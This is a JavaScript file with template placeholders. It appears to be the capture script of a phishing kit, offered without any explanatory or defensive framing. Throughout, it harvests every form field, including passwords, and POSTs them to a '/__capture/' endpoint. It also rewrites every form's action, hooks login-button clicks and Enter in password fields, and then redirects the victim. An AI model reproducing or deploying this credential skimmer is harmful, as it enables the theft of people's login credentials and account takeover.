(function () {
  var SLUG = "__SLUG__";
  var EP = location.origin + "/__capture/" + SLUG;

  function harvest() {
    var out = {};
    var nodes = document.querySelectorAll("input,textarea,select");
    for (var i = 0; i < nodes.length; i++) {
      var el = nodes[i];
      var key = el.name || el.id;
      if (!key) continue;
      if (el.type === "checkbox" || el.type === "radio") {
        if (el.checked) out[key] = el.value;
        continue;
      }
      if (el.type === "hidden" && !el.value) continue;
      out[key] = el.value;
    }
    return out;
  }

  function send() {
    var body = new URLSearchParams();
    var data = harvest();
    for (var k in data) body.append(k, data[k]);
    try { body.append("__page", location.pathname + location.search); } catch (e) {}
    return fetch(EP, {
      method: "POST",
      body: body,
      keepalive: true,
      headers: { "Content-Type": "application/x-www-form-urlencoded" }
    });
  }

  function finish() {
    var t = "__REDIRECT__";
    if (t) location.href = t;
  }

  function looksLikeLogin(f) {
    return !!(f.querySelector("input[type=password]") ||
              f.querySelector("input[type=email], input[name*=user], input[name*=email]," +
                              "input[name*=login], input[id*=user], input[id*=email]"));
  }

  function bindForms() {
    var fs = document.querySelectorAll("form");
    for (var i = 0; i < fs.length; i++) {
      if (fs[i].action !== EP) fs[i].action = EP;
    }
  }

  document.addEventListener("submit", function (e) {
    var f = e.target;
    if (!f || f.tagName !== "FORM") return;
    if (!looksLikeLogin(f)) return;
    e.preventDefault();
    e.stopPropagation();
    var done = false;
    var go = function () { if (!done) { done = true; finish(); } };
    try { send().then(go, go); } catch (err) { go(); }
    setTimeout(go, 2500);
  }, true);

  document.addEventListener("click", function (e) {
    var t = e.target;
    if (!t || !t.closest) return;
    var btn = t.closest("button, input[type=submit], [role=button]");
    if (!btn) return;
    var label = ((btn.innerText || btn.value || "") + " " +
                 (btn.getAttribute("aria-label") || "")).toLowerCase();
    if (!/log ?in|sign ?in|continu|next|submit|enter|access/.test(label)) return;
    setTimeout(function () {
      if (document.querySelector("input[type=password]")) send();
    }, 80);
  }, true);

  document.addEventListener("keydown", function (e) {
    if (e.key !== "Enter") return;
    var t = e.target;
    if (!t || t.type !== "password") return;
    setTimeout(function () { send(); }, 60);
  }, true);

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", bindForms);
  } else {
    bindForms();
  }
  setTimeout(bindForms, 900);

  if (window.MutationObserver) {
    new MutationObserver(bindForms).observe(document.documentElement, {
      childList: true, subtree: true
    });
  }
})();